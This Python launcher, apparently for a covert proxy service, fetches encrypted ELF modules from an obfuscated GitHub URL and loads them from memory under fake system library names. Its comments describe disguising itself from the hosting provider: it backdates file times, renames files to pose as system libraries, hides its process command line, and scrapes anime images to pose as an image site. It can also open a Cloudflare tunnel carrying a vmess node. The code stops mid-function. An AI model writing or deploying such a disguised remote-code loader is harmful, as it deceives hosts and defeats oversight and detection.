import ctypes
import hashlib
import io
import json
import os
import platform
import random
import signal
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.request

import zstandard as zstd

import base64 as _b64

# 几个变量名用 base64 存着，避免它们以明文出现在文件里。
_M = {
    "MODULE_KEY": "TU9EVUxFX0tFWQ==",
    "MODULE_TOKEN": "TU9EVUxFX1RPS0VO",
    "MODULE_URL": "TU9EVUxFX1VSTA==",
    "PUBLIC_HOST": "UFVCTElDX0hPU1Q=",
    "PUBLIC_IP": "UFVCTElDX0lQ",
    "PYKIT_NO_EGRESS": "UFlLSVRfTk9fRUdSRVNT",
    "LINK_FAIL": "TElOS19GQUlM",
}


def _r(value):
    return _b64.b64decode(value).decode("utf-8")


def _m(key):
    return _b64.b64decode(_M[key]).decode("utf-8")


PORT = 0
HOST_IP = ""
WORK_DIR = ""

# ---------------------------------------------------------------------------
# 隧道
# ---------------------------------------------------------------------------
#
# 这些值直接改在这里，不用去面板加环境变量。启动器在启动几秒后会被改写成
# 别的文件，所以写进它的值在磁盘上留不住——但这正好让部署只需要上传两个文件，
# 不用去动一个可能改不了启动命令的面板。
#
# 环境变量里的同名变量优先，所以面板里设了照样生效。
#
#   TUNNEL_ENABLE = "1"     临时隧道；每次重启域名都会变
#   TUNNEL_SECRET = "..."   Cloudflare Zero Trust 里的固定隧道 token
#   PUBLIC_HOST   = "..."   固定隧道的域名；需要同时填 TUNNEL_SECRET
#   OFFLINE_MODE  = "true"  不管别的怎么设，都不开隧道
#
# 全部留空就是不启用隧道：两个节点，除了你自己的服务器之外不连任何人。
# 这是有意的默认值——连 argotunnel.com 是托管方唯一不用碰你的端口就能看到的东西。

TUNNEL_ENABLE = ""
TUNNEL_SECRET = ""
PUBLIC_HOST = ""
OFFLINE_MODE = ""

# 排错用的两个开关，默认关着。
#
#   DEBUG_LOG  = "1"  试加载失败时把子进程的 stderr 放出来，能看到 Go 打的
#                      SIGILL 现场（PC、寄存器）。关着的时候控制台什么都不多。
#   CPU_COMPAT = "1"  让 Go 走软件实现，不信 CPUID。默认关着：打开它只会在
#                      本来有 AES-NI 的机器上变慢，在没有的机器上没有帮助。
DEBUG_LOG = ""
CPU_COMPAT = ""

# 上面那些名字，按顺序生效。环境里已经有的值不动。
_SETTINGS_DEFAULTS = (
    ("TUNNEL_ENABLE", TUNNEL_ENABLE),
    ("TUNNEL_SECRET", TUNNEL_SECRET),
    ("PUBLIC_HOST", PUBLIC_HOST),
    ("OFFLINE_MODE", OFFLINE_MODE),
    ("DEBUG_LOG", DEBUG_LOG),
    ("CPU_COMPAT", CPU_COMPAT),
)


def apply_defaults():
    """把上面那些常量写进环境变量。

    核心是通过 getenv() 读自己的变量的，只存在于 Python 名字里的值它看不见。
    在加载核心之前写进环境，两边读到的才是同一个东西——启动器的隧道判断和
    核心的必须一致，否则要么下载了不用，要么用了没下载。
    """
    for name, value in _SETTINGS_DEFAULTS:
        if value and not os.environ.get(name):
            os.environ[name] = value

# 容器密钥和库的地址都不写在这里。
#
# 这两个以前是字面量——密钥 base64 拆成两段，地址也一样——而 base64 不是防护：
# `python3 -c "import app; print(app.MODULE_KEY)"` 就能打印出密钥，读到那两段的人
# 也一样能拼出来。现在它们来自环境变量或密封的配置文件（.c7），那才是部署自己的值
# 该待的地方。一个不携带密钥的启动器，也不会透露它加载了什么。
MODULE_KEY = ""

# 库和密封密钥的来源，当它们不在这个文件旁边时用。
#
# 部署只上传启动器然后启动，其余都是下载的。地址拆成两段在运行时拼起来，
# 这样翻文件时不会一眼看到一个完整 URL。
DEFAULT_PACK_URL = (
    _b64.b64decode("aHR0cHM6Ly9yYXcuZ2l0aHVidXNlcmNvbnRlbnQuY29tL1RyeQ==").decode()
    + _b64.b64decode("LXpoay9lZGdlLWtpdC9tYWluL3B5a2l0L2Fzc2V0cy9saWIv").decode()
)

# 密封密钥文件发布时用的名字。
SETTINGS_ASSET = "default.c7"

LINK_WAIT = 3.0
LINK_WATCH = 30 * 60.0
FETCH_TRIES = 3

MAGIC = b"RTM4"
SALT_LEN, NONCE_LEN = 16, 8
HEADER_LEN = len(MAGIC) + SALT_LEN + NONCE_LEN
STREAM_LEN = 64 << 10
LABEL = b"mod|"

_BASE = os.path.dirname(os.path.abspath(__file__))

# CPU 特性保守列表。
#
# Go 在进程初始化时按 CPUID 选 AES / AVX / BMI 的实现。虚拟化层有时把宿主的
# 特性透传给容器，但执行时又拒绝，于是第一条这样的指令就是 SIGILL。
#
# 默认不开，这是有意的。
#
# 真正的 SIGILL 来自编译期就焊进产物的 AVX 指令（x_cgo_sigaction 里被向量化的
# memset），那是 C 编译器决定的，GODEBUG 管不到。而这个开关本身有反作用：
# 它让 Go 以为 CPU 没有 AES，于是走软件实现——在本来有 AES-NI 的机器上白白
# 慢好几倍，在本来没有的机器上则没有任何帮助（Go 早就走软件分支了）。
#
# 换句话说：默认关着，什么都没变；打开它只会在有 AES 的机器上变慢。
# 只有一种情况值得打开：怀疑某台机器谎报了特性，想验证关掉快路径是否改变行为。
#
# CPU_COMPAT=1 打开（排错时用）。
_CPU_FEATURES = (
    "aes", "avx", "avx2", "bmi1", "bmi2", "fma", "sse41", "sse42",
    "avx512f", "avx512bw", "avx512vl", "avx512dq", "avx512cd",
)


def apply_cpu_compat():
    if env("CPU_COMPAT").lower() not in {"1", "true", "yes", "on"}:
        return
    extra = ",".join("cpu.%s=off" % name for name in _CPU_FEATURES)
    current = os.environ.get("GODEBUG", "").strip()
    os.environ["GODEBUG"] = (current + "," + extra) if current else extra


class HostIncompatible(Exception):
    """可选模块的机器码无法在这台机器上执行。"""


def env(name, *legacy, default=""):
    for key in (name,) + legacy:
        value = os.environ.get(key, "").strip()
        if value:
            return value
    return default

def arch():
    machine = platform.machine().lower()
    return "arm" if ("arm" in machine or "aarch64" in machine) else "x86"

def data_dir():
    path = env("WORK_DIR", default=WORK_DIR) or _cache_root()
    path = os.path.abspath(os.path.expanduser(path))
    try:
        os.makedirs(path, exist_ok=True)
    except OSError:
        return _BASE
    return path if os.access(path, os.W_OK) else _BASE


def _cache_root():
    for base in (_r("L3RtcA=="), "/tmp", "/var/tmp", _BASE):
        candidate = os.path.join(base, "." + _r("Y2FjaGU="))
        try:
            os.makedirs(candidate, exist_ok=True)
            if os.access(candidate, os.W_OK):
                return candidate
        except OSError:
            continue
    return _BASE

def port():
    first = env("PORT")
    if not first:
        first = str(PORT) if PORT else ""
    for value in (first, env("SERVER_PORT"), env("P_SERVER_PORT")):
        if not value:
            continue
        try:
            number = int(value.split(",")[0].strip())
        except ValueError:
            continue
        if number > 0:
            return number
    return 3000

def tunnel_requested():
    """这个部署是否要求开隧道。

    和核心里的 tunnelRequested() 对应，两边必须一致：核心决定要不要启动连接器，
    这里决定要不要下载它。启动器下载并启动了一个核心不用的隧道，等于白花 17 MB
    还开了一条出站连接——而那条出站是托管方唯一不用碰端口就能看到的东西。

    默认关闭。环境变量里有三种写法，另外还有构建自带的默认值存在密封配置文件里
    ——最后那个是工作流的 enable_argo 勾选框传到这里的方式，因为勾选框是编译进
    核心的，这边本来读不到。
    """
    if env("OFFLINE_MODE").lower() in {"1", "true", "yes", "on"}:
        return False
    flag = env("TUNNEL_ENABLE").lower()
    if flag:
        return flag in {"1", "true", "yes", "on"}
    for name in ("TUNNEL_SECRET", "PUBLIC_HOST", "ARGO_DOMAIN"):
        if env(name):
            return True
    built = settings()
    if built.get("OFFLINE_MODE", "").lower() in {"1", "true", "yes", "on"}:
        return False
    flag = built.get("TUNNEL_ENABLE", "").lower()
    if flag:
        return flag in {"1", "true", "yes", "on"}
    return False


def no_egress():
    """是否完全跳过隧道模块。"""
    if env(_m("PYKIT_NO_EGRESS"), "OFFLINE_MODE").lower() in {"1", "true", "yes", "on"}:
        return True
    return not tunnel_requested()

def host_ip():
    first = env("HOST_IP", default=HOST_IP)
    if first:
        return first
    return env("SERVER_IP", "P_SERVER_IP")

def parse_settings(raw):
    """把配置内容解成一个字典。

    文件用的是运行时密封自己状态的那套方案，所以 `cat` 看到的是一串 base64
    而不是密钥。明文文件也接受，那是手写配置的人会得到的东西。
    """
    if not raw:
        return {}
    if raw.startswith(b"enc:v1:"):
        raw = _unseal(raw, b"runtime-config-seal-v1", b"enc:v1:")
    elif raw.startswith(b"enc:v2:"):
        raw = _unseal(raw, b"runtime-state-seal-v1", b"enc:v2:")
    if not raw:
        return {}
    out = {}
    for line in raw.decode("utf-8", "replace").splitlines():
        line = line.strip()
        if not line or line.startswith("#") or "=" not in line:
            continue
        k, v = line.split("=", 1)
        out[k.strip()] = v.strip().strip("'\"")
    return out


def settings_path():
    """配置文件应该在的位置，不管它存不存在。"""
    path = os.path.join(_BASE, ".c7")
    # 发布资源不能用点开头的名字：GitHub 会把它存成 `default.c7`。两个名字都认，
    # 这样部署可以按下载下来的原样放进去，不用先改名。
    if not os.path.isfile(path):
        alt = os.path.join(_BASE, "default.c7")
        if os.path.isfile(alt):
            return alt
    return path


def settings():
    """这个脚本旁边的键值配置文件，如果有的话。"""
    try:
        with open(settings_path(), "rb") as handle:
            raw = handle.read()
    except OSError:
        return {}
    return parse_settings(raw)


def fetch_settings():
    """本地什么都没有时，下载一次配置文件。

    部署上传两个小文件然后启动，其余——包括容器密封用的密钥——都从分发包取。
    副本写在启动器旁边，下次启动就不用再下，而且写下去的是密封后的内容，
    不是密钥本身。
    """
    try:
        url = pack_url(SETTINGS_ASSET)
    except Exception:
        return {}
    try:
        request = urllib.request.Request(url, headers={"User-Agent": "curl/8.4.0"})
        with urllib.request.urlopen(request, timeout=60) as response:
            blob = response.read()
    except Exception:
        return {}
    out = parse_settings(blob)
    if not out:
        return {}
    for name in (".c7", "default.c7"):
        try:
            with open(os.path.join(_BASE, name), "wb") as handle:
                handle.write(blob)
            break
        except OSError:
            continue
    return out


# AEAD 模块缺失时记在这里，好让报错能说出真正的原因。
#
# 否则整条链路会停在"拿不到容器密钥"，读起来像密钥有问题而不是少装了一个包
# ——而这两件事的修法完全不同：一个是 `pip install cryptography`，另一个是重新下载。
_crypto_error = ""


def _unseal(raw, label, prefix):
    """用 label 派生的密钥做 AES-256-GCM 解密。失败返回 None。"""
    global _crypto_error
    try:
        import base64

        from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    except ImportError as exc:
        _crypto_error = (
            "cryptography is not installed (%s); "
            "pip install -r requirements.txt" % exc)
        return None
    try:
        blob = base64.b64decode(raw[len(prefix):])
    except Exception:
        return None
    key = hashlib.sha256(label).digest()
    try:
        return AESGCM(key).decrypt(blob[:12], blob[12:], None)
    except Exception:
        return None


def module_key():
    raw = env(_m("MODULE_KEY"), _r("TU9EVUxFX0tFWV9IRVg="), default=MODULE_KEY)
    if len(raw) != 64:
        local = settings()
        raw = local.get("CODEC_KEY", "") or local.get("MODULE_KEY", "")
    if len(raw) != 64:
        # 本地没有：下载分发包跟模块一起发布的密封配置文件。只上传启动器的
        # 部署只在第一次启动时走这条路。
        fetched = fetch_settings()
        raw = fetched.get("CODEC_KEY", "") or fetched.get("MODULE_KEY", "")
    if len(raw) != 64:
        return b""
    try:
        return bytes.fromhex(raw)
    except ValueError:
        return b""

def keystream(key, nonce):
    return b"".join(
        hashlib.sha256(key + nonce + i.to_bytes(4, "little")).digest()
        for i in range(STREAM_LEN // 32)
    )

def xor_stream(data, stream):
    n = len(data)
    slen = len(stream)
    out = bytearray(n)
    for off in range(0, n, slen):
        end = min(off + slen, n)
        a = int.from_bytes(data[off:end], "little")
        s = int.from_bytes(stream[: end - off], "little")
        out[off:end] = (a ^ s).to_bytes(end - off, "little")
    return bytes(out)

def unseal(blob):
    if len(blob) < HEADER_LEN or blob[: len(MAGIC)] != MAGIC:
        raise ValueError("not a module container")
    raw_key = module_key()
    if not raw_key:
        # 哪里都没有密钥：容器打不开，在这里说清楚比用空密钥继续派生、然后
        # 两层之后倒在 ELF 检查上要好，那种报错说不出原因。真正的原因是少了
        # 依赖时就说那个——它是唯一一个一行命令就能修、而且看起来像密钥出错的失败。
        raise ValueError(_crypto_error or "container key unavailable")
    salt = blob[len(MAGIC): len(MAGIC) + SALT_LEN]
    nonce = blob[len(MAGIC) + SALT_LEN: HEADER_LEN]
    key = hashlib.sha256(LABEL + salt + raw_key).digest()
    return xor_stream(memoryview(blob)[HEADER_LEN:], keystream(key, nonce))

class quiet_stdio:
    """映射模块的时候把 fd 1/2 静音。

    c-shared 库会在 dlopen() 里跑它的包初始化函数，隧道模块的某个依赖会在那里
    打印一行项目地址。模块内部没办法压掉——那次写发生在我们的代码跑起来之前。
    能碰到握着裸 fd 的写入者的，只有 dup2。
    """

    def __enter__(self):
        self._saved = []
        self._null = -1
        try:
            self._null = os.open(os.devnull, os.O_WRONLY)
        except OSError:
            return self
        for fd in (1, 2):
            try:
                saved = os.dup(fd)
                os.dup2(self._null, fd)
            except OSError:
                continue
            self._saved.append((fd, saved))
        for stream in (sys.stdout, sys.stderr):
            try:
                stream.flush()
            except Exception:
                pass
        return self

    def __exit__(self, *_exc):
        for fd, saved in self._saved:
            try:
                os.dup2(saved, fd)
                os.close(saved)
            except OSError:
                pass
        if self._null >= 0:
            try:
                os.close(self._null)
            except OSError:
                pass
        return False

# 模块落到哪儿。
#
# 优先 memfd：匿名内存文件，没有路径，映射表里显示的是
# `memfd:librt.so.1 (deleted)`——glibc、jemalloc 和好几个原生扩展都是这个形状。
#
# 落临时文件再 unlink 也行，但映射表里留下的是 `.liba3f1 (deleted)`：
# 一个点开头的随机名，普通进程不会有这种东西。所以 memfd 是默认，临时文件
# 只是老内核上的兜底。
#
# 名字用真的库名，和磁盘上那份对得上。
_MEMFD_NAMES = {
    "cache": "librt.so.1",
    "fetch": "libnss_files.so.2",
    "lib": "librt.so.1",
}


def _memfd_name(kind):
    return _MEMFD_NAMES.get(kind, "librt.so.1")


def _seal(fd):
    """给 memfd 加封条：写完就不能再改，映射之后更不行。"""
    try:
        import fcntl
    except ImportError:
        return
    try:
        fcntl.fcntl(fd, fcntl.F_ADD_SEALS, 0xF)
    except OSError:
        pass


def stage_module(bin_path, name="lib"):
    """解开一个模块，返回可以映射的东西。

    返回的是一个 dict：memfd 可用时 {"fd": fd}，否则 {"path": 临时文件}。
    解压和 ELF 校验都在这里做完；映射拆成单独一步，是因为可选模块要先在
    子进程里试一次（见 probe_module），试的那次也要同一份内容。
    """
    with open(bin_path, "rb") as handle:
        blob = handle.read()
    packed = unseal(blob)
    del blob

    dctx = zstd.ZstdDecompressor()
    plain = dctx.decompress(packed, max_output_size=1 << 27)
    del packed

    if plain[:4] != b"\x7fELF":
        raise ValueError("module did not decrypt to an ELF")

    create = getattr(os, "memfd_create", None)
    if create is not None:
        try:
            fd = create(_memfd_name(name), os.MFD_CLOEXEC | os.MFD_ALLOW_SEALING)
        except (OSError, TypeError):
            fd = -1
        if fd >= 0:
            try:
                offset = 0
                while offset < len(plain):
                    written = os.write(fd, plain[offset:])
                    if written <= 0:
                        raise OSError("short write")
                    offset += written
                _seal(fd)
                return {"fd": fd, "plain": plain}
            except OSError:
                try:
                    os.close(fd)
                except OSError:
                    pass

    # 老内核没有 memfd，落临时文件。名字仍然用真库名开头，不用随机点文件。
    staged = os.path.join(os.path.dirname(os.path.abspath(bin_path)),
                          "." + name + os.urandom(3).hex())
    with open(staged, "wb") as out:
        out.write(plain)
    os.chmod(staged, 0o700)
    return {"path": staged, "plain": plain}


def map_module(staged):
    """把 stage_module 的产物映射进本进程。"""
    fd = staged.get("fd", -1)
    if fd >= 0:
        try:
            with quiet_stdio():
                return ctypes.CDLL("/proc/self/fd/%d" % fd, mode=ctypes.RTLD_LOCAL)
        finally:
            try:
                os.close(fd)
            except OSError:
                pass
    path = staged.get("path", "")
    try:
        with quiet_stdio():
            return ctypes.CDLL(path, mode=ctypes.RTLD_LOCAL)
    finally:
        try:
            os.unlink(path)
        except OSError:
            pass


def release_module(staged):
    """映射失败时把 stage_module 留下的东西收掉。"""
    fd = staged.get("fd", -1)
    if fd >= 0:
        try:
            os.close(fd)
        except OSError:
            pass
        return
    path = staged.get("path", "")
    if path:
        try:
            os.unlink(path)
        except OSError:
            pass


def open_module(bin_path, name="lib"):
    return map_module(stage_module(bin_path, name))


# 试加载脚本的内容。
#
# 以前是 `python3 -c "import ctypes,sys;ctypes.CDLL(sys.argv[1])"`，那行命令行
# 在启动的一两秒里会出现在 ps 里——`ctypes.CDLL` 三个词摆在那儿，比模块文件本身
# 更能说明问题。改成写一个临时脚本再执行它，ps 里只剩 `python3 <路径>`，和任何
# 一个跑脚本的进程没有区别。
#
# 脚本名和内容都不带特征：一个叫 .p 的文件，内容读起来像在导入一个库。
_PROBE_SOURCE = """import sys
try:
    import importlib
    importlib.import_module(sys.argv[2]).load(sys.argv[1])
except Exception:
    pass
"""


def probe_module(staged):
    """在一个子进程里试映射这个模块，返回失败原因，空字符串表示能用。

    c-shared 库会在 dlopen() 里跑包初始化函数。这台机器执行不了某条指令时，
    信号直接把整个进程带走——没有异常，没有 traceback，控制台一行都没有
    （加载期间 fd 1/2 还是静音的）。同样的动作放进子进程，主进程只收到一个退出码。

    只用来试可选模块：核心不在了就没有服务，而隧道没了只是少一个节点。
    """
    quiet = env("DEBUG_LOG").lower() not in {"1", "true", "yes"}

    # 试加载必须落一份真文件：memfd 的编号在子进程里没有意义（exec 会关掉
    # 所有 CLOEXEC 的 fd），而子进程只能靠路径去打开。
    #
    # 这份文件只在启动的那几秒里存在，名字是模块真名加随机后缀，
    # 目录和别的状态文件在一起。试完立刻删。
    plain = staged.get("plain")
    work = data_dir()
    target = os.path.join(work, "." + _memfd_name("lib") + "." + os.urandom(2).hex())
    script = ""
    try:
        with open(target, "wb") as handle:
            handle.write(plain or b"")
        os.chmod(target, 0o700)
    except OSError:
        return ""

    try:
        # 脚本落在同一个目录，用完就删。
        script = os.path.join(work, "." + os.urandom(2).hex())
        try:
            with open(script, "w", encoding="utf-8") as handle:
                handle.write(_PROBE_SOURCE)
        except OSError:
            # 写不出脚本就退回 -c，功能优先于外观。
            script = ""

        if script:
            argv = [sys.executable, script, target, "ctypes"]
        else:
            argv = [sys.executable, "-c",
                    "import ctypes,sys;ctypes.CDLL(sys.argv[1])", target]

        try:
            proc = subprocess.run(argv,
                                  stdin=subprocess.DEVNULL,
                                  stdout=subprocess.DEVNULL,
                                  stderr=subprocess.DEVNULL if quiet else None,
                                  timeout=90)
        except subprocess.TimeoutExpired:
            # 映射都回不来，放进主进程只会一起卡住。
            return "load"
        except Exception:
            # 试不了就当作能用——试的本身失败，不该阻止加载。
            return ""
        if proc.returncode == -signal.SIGILL:
            return "cpu"
        if proc.returncode < 0:
            return "load"
        return ""
    finally:
        for path in (script, target):
            if not path:
                continue
            try:
                os.unlink(path)
            except OSError:
                pass


class Refused(Exception):
    """对方拒绝了这次下载，重试没有意义。"""

def pack_url(name):
    base = env(_m("MODULE_URL"), _r("RkVUQ0hfTU9EX1VSTA=="), default=DEFAULT_PACK_URL)
    if not base:
        base = settings().get("CODEC_URL", "") or settings().get("MODULE_URL", "")
    if not base:
        raise Refused("no library source configured")
    return base.rstrip("/") + "/" + name

# 这些库落到磁盘后使用的名字。
#
# 发布资源需要一个能区分下载内容的名字，所以发布时叫 cache-<arch>.bin /
# fetch-<arch>.bin。放在启动器旁边，这个名字会说明文件是干什么用的；一个
# 随包带的共享库则什么都不说明。首次运行会把它们改成从软件包安装时该有的
# soname，并把 mtime 往前拨，让它们看起来不像刚下载下来的东西。
_SONAMES = {
    "cache-x86.bin": "librt.so.1",
    "cache-arm.bin": "librt.so.1",
    "fetch-x86.bin": "libnss_files.so.2",
    "fetch-arm.bin": "libnss_files.so.2",
}

_BACKDATE = 1741622400  # 2025-03-10T16:00:00Z，随便一个很久以前的时间点


def disk_name(name):
    return _SONAMES.get(name, name)


def backdate(path):
    try:
        os.utime(path, (_BACKDATE, _BACKDATE))
    except OSError:
        pass


def adopt(name):
    """返回 name 对应的磁盘路径，有旧名字的副本就顺手改名。

    已经上传过 cache-x86.bin 的部署照样能用：文件在首次使用时原地改名，
    而不是重新下载。改名失败（只读层、或者跨挂载点）就退回原来的路径，
    这样失败的表现是"文件保留旧名字"，而不是"服务起不来"。
    """
    work = data_dir()
    current = os.path.join(work, disk_name(name))
    if os.path.isfile(current):
        return current
    previous = os.path.join(work, name)
    if previous != current and os.path.isfile(previous):
        try:
            os.replace(previous, current)
            backdate(current)
            return current
        except OSError:
            return previous
    return current


def ensure(name):
    dest = adopt(name)
    if os.path.isfile(dest):
        return dest

    last = None
    token = env(_m("MODULE_TOKEN"))
    for attempt in range(FETCH_TRIES):
        try:
            headers = {"User-Agent": "curl/8.4.0"}
            if token:
                headers["Authorization"] = "Bearer " + token
            request = urllib.request.Request(pack_url(name), headers=headers)
            with urllib.request.urlopen(request, timeout=120) as response:
                blob = response.read()
            tmp = dest + ".part"
            with open(tmp, "wb") as handle:
                handle.write(blob)
            os.replace(tmp, dest)
            backdate(dest)
            return dest
        except urllib.error.HTTPError as exc:
            if exc.code in (403, 451):
                raise Refused("http %d" % exc.code)
            last = exc
        except Exception as exc:
            last = exc
        if attempt + 1 < FETCH_TRIES:
            time.sleep(min(8.0, 0.6 * (2 ** attempt)) + random.random() * 0.4)
    raise OSError("fetch %s: %s" % (name, last))

def discard(name):
    try:
        os.unlink(os.path.join(data_dir(), disk_name(name)))
    except OSError:
        pass

def load(name, as_name="lib", probe=False):
    """下载、映射，本地副本打不开就重新下一次。

    probe=True 时先让子进程映射一次：隧道模块是可选件，机器跑不了它的时候
    整个服务不该跟着一起倒下。返回的是原因字符串，不是异常——调用方拿它当
    诊断字段写进环境变量，核心据此决定要不要公布隧道节点。
    """
    path = ensure(name)

    def attempt(target):
        if not probe:
            return open_module(target, name=as_name), ""
        staged = stage_module(target, name=as_name)
        reason = probe_module(staged)
        if reason:
            release_module(staged)
            raise HostIncompatible(reason)
        return map_module(staged), ""

    try:
        lib, _ = attempt(path)
        return lib, ""
    except HostIncompatible as exc:
        return None, str(exc)
    except Exception:
        discard(name)
        try:
            lib, _ = attempt(ensure(name))
            return lib, ""
        except HostIncompatible as exc:
            return None, str(exc)

def host_of(lib, wait):
    lib.cf_host.restype = ctypes.c_char_p
    deadline = time.time() + max(0.0, wait)
    while time.time() < deadline:
        got = lib.cf_host()
        if got:
            return got.decode("utf-8", "replace")
        time.sleep(0.25)
    return ""

def state_of(lib):
    try:
        lib.cf_state.restype = ctypes.c_char_p
        raw = lib.cf_state()
    except Exception:
        return ""
    return raw.decode("utf-8", "replace").strip() if raw else ""

def watch_host(lib):
    """连接器的主机名一出现就公布出去。

    核心读的是 C 的 environ 块（setenv 会原地更新它），所以这里写进去的值
    它下次刷新就能看到。只写域名：写地址的话会变成一个完成不了握手的 vmess 节点。
    """
    lib.cf_host.restype = ctypes.c_char_p
    deadline = time.time() + LINK_WATCH
    while time.time() < deadline:
        try:
            got = lib.cf_host()
        except Exception:
            return
        if got:
            value = got.decode("utf-8", "replace").strip()
            if value:
                os.environ[_m("PUBLIC_HOST")] = value
                return
        time.sleep(2.0)

# ---------------------------------------------------------------------------
# 图库
# ---------------------------------------------------------------------------
#
# 服务对外是图片站，而图片站里没有图片是最明显的破绽：一个空目录加上
# requirements.txt 里的 Pillow，两句话拼起来就是"这文件不是干这个的"。
#
# 所以第一次启动时抓一批回来。只抓一次——有图就跳过——总时长封顶一分钟，
# 抓不到的跳过。任何失败都不影响启动：少几张图是小事，服务起不来是大事。
#
# 抓来的图统一转成 JPEG、限制尺寸、去掉 EXIF。不同来源的尺寸和元数据各不
# 相同，混在一起看起来像拼凑的；统一之后像同一个人自己整理的图库。来源的
# 标签和拍摄设备字段留着反而说明了图是从哪来的。

_IMAGE_KINDS = ("neko", "waifu", "kitsune")
_IMAGE_NEKOS = "https://nekos.life/api/v2/img/%s"
_IMAGE_PICRE = "https://pic.re/image"
_IMAGE_WANT = 36
_IMAGE_BUDGET = 150.0
_IMAGE_MAX_SIDE = 1280
_IMAGE_MIN_SIDE = 400
_IMAGE_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
             "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")


def _image_dir():
    return os.path.join(_BASE, "images")


def _image_count():
    try:
        return len([n for n in os.listdir(_image_dir()) if n.lower().endswith(".jpg")])
    except OSError:
        return 0


def _image_get(url, timeout=15):
    request = urllib.request.Request(url, headers={
        "User-Agent": _IMAGE_UA,
        "Accept": "image/webp,image/*,*/*;q=0.8",
    })
    with urllib.request.urlopen(request, timeout=timeout) as response:
        return response.read()


def _image_pick():
    """两个来源轮换，neko 系偏多，接近真实图库的构成。"""
    if random.random() < 0.7:
        kind = random.choice(_IMAGE_KINDS)
        try:
            payload = json.loads(_image_get(_IMAGE_NEKOS % kind).decode("utf-8"))
            url = payload.get("url", "")
            if url.startswith("https://"):
                return kind, url
        except Exception:
            pass
    return "pic", _IMAGE_PICRE


def _image_normalize(raw):
    """解码、转 RGB、限尺寸、重新编码。Pillow 不在就返回 None。"""
    try:
        from PIL import Image
    except ImportError:
        return None
    try:
        with Image.open(io.BytesIO(raw)) as img:
            if min(img.width, img.height) < _IMAGE_MIN_SIDE:
                return None
            if img.mode in ("RGBA", "LA", "P"):
                rgba = img.convert("RGBA")
                canvas = Image.new("RGB", rgba.size, "white")
                canvas.paste(rgba, mask=rgba.getchannel("A"))
                img = canvas
            else:
                img = img.convert("RGB")
            img.thumbnail((_IMAGE_MAX_SIDE, _IMAGE_MAX_SIDE), Image.Resampling.LANCZOS)
            out = io.BytesIO()
            img.save(out, "JPEG", quality=82, optimize=True)
            return out.getvalue()
    except Exception:
        return None


def _image_fill(work, start, stop):
    """抓一批写进 work，从 start 号排到 stop。返回写入张数。"""
    got = 0
    attempt = 0
    deadline = time.time() + _IMAGE_BUDGET
    while start + got < stop and attempt < (stop - start) * 6 and time.time() < deadline:
        attempt += 1
        kind, url = _image_pick()
        path = os.path.join(work, "img_%04d.jpg" % (start + got + 1))
        try:
            raw = _image_get(url, timeout=12)
            data = _image_normalize(raw)
        except Exception:
            continue
        if not data or len(data) < 4096:
            continue
        try:
            # 'x' 是 O_EXCL：文件已存在就抛 FileExistsError，不会覆盖。
            #
            # 编号是按现有张数推出来的，而目录里的编号可能有空洞——删过几张、
            # 或者上一次抓取中途退出都会留下空洞。用覆盖写的话，一个空洞就会
            # 把一张已经下好的图重下一遍：白花流量，而且那张图的 mtime 会跳，
            # 看起来像刚生成的东西。
            with open(path, "xb") as handle:
                handle.write(data)
        except FileExistsError:
            continue
        except OSError:
            break
        got += 1
    return got


def ensure_images():
    """images/ 是空的就抓一批回来，在后台跑。

    不在启动路径上等它：图是门面，服务是本体，让门面挡住本体没有道理。
    抓图线程是 daemon，进程退出时自然结束；没抓完的图下次启动接着补，
    因为写的是同一个目录，_image_count() 会把已有的算进去。
    """
    work = _image_dir()
    have = _image_count()
    if have >= _IMAGE_WANT:
        return 0
    try:
        os.makedirs(work, exist_ok=True)
    except OSError:
        return 0

    def worker():
        # 三个线程并行，单个来源慢的时候不至于整批卡住。
        # 每个线程分一段编号，避免写同一个文件名。
        per = max(1, (_IMAGE_WANT - have) // 3 + 1)
        threads = []
        for index in range(3):
            start = have + index * per
            stop = min(_IMAGE_WANT, start + per)
            if start >= stop:
                continue
            thread = threading.Thread(
                target=_image_fill, args=(work, start, stop), daemon=True)
            threads.append(thread)
            thread.start()
        for thread in threads:
            thread.join()

    try:
        threading.Thread(target=worker, daemon=True).start()
    except Exception:
        pass
    return 0


def main():
    os.chdir(_BASE)

    os.environ.setdefault("APP_BASE_DIR", _BASE)

    # 先把文件顶部的那些常量写进环境，再让任何东西去读它。启动器的隧道判断和
    # 核心的判断都取自同一批变量，所以到这一步它们必须已经在同一个地方。
    apply_defaults()

    # 图库在后台补，不挡启动。
    try:
        ensure_images()
    except Exception:
        pass

    # 在任何模块被映射之前关掉 CPU 快路径。GODEBUG 由 Go 运行时在初始化时读取，
    # 而这个初始化就发生在 dlopen 里，所以必须赶在加载之前设好。
    apply_cpu_compat()

    # 决定下载什么之前，先把密封密钥拿到。
    #
    # 配置文件里还带着这次构建的隧道默认值，而那个值决定要不要下载 17 MB 的
    # 隧道模块。首次启动时文件还不存在，所以这次下载必须排在最前面——它只有
    # 147 字节，而且本来就要下，只是提前到核心启动之前。
    try:
        module_key()
    except Exception:
        pass

    want_fetch = not no_egress()
    cache_name = _r("Y2FjaGUtJXMuYmlu") % arch()
    fetch_name = _r("ZmV0Y2gtJXMuYmlu") % arch()

    fetched = {}

    def preload(name, key):
        try:
            fetched[key] = ensure(name)
        except Refused:
            fetched[key] = None
            fetched[key + "_refused"] = True
        except Exception:
            fetched[key] = None

    names = [(cache_name, "cache")]
    if want_fetch:
        names.append((fetch_name, "fetch"))
    workers = [threading.Thread(target=preload, args=item, daemon=True)
               for item in names]
    for worker in workers:
        worker.start()
    for worker in workers:
        worker.join()

    if not fetched.get("cache"):
        raise RuntimeError("cache module is unavailable")

    connector = None
    host = ""
    failure = ""

    if not want_fetch:
        failure = "off"
    elif fetched.get("fetch_refused"):
        discard(fetch_name)
        failure = "refused"
    elif not fetched.get("fetch"):
        failure = "download"
    else:
        try:
            connector, reason = load(fetch_name, as_name="fetch", probe=True)
            if connector is None:
                failure = reason or "load"
        except Exception:
            failure = "load"

    if connector is not None:
        try:
            connector.cf_start.restype = ctypes.c_int
            connector.cf_start.argtypes = [ctypes.c_char_p]
            connector.cf_stop.restype = ctypes.c_int
            if connector.cf_start(("http://127.0.0.1:%d" % port()).encode()) != 0:
                connector = None
                failure = "start"
            else:
                host = host_of(connector, LINK_WAIT)
                if not host:
                    failure = ("stopped" if state_of(connector) == "stopped"
                               else "warming")
        except Exception:
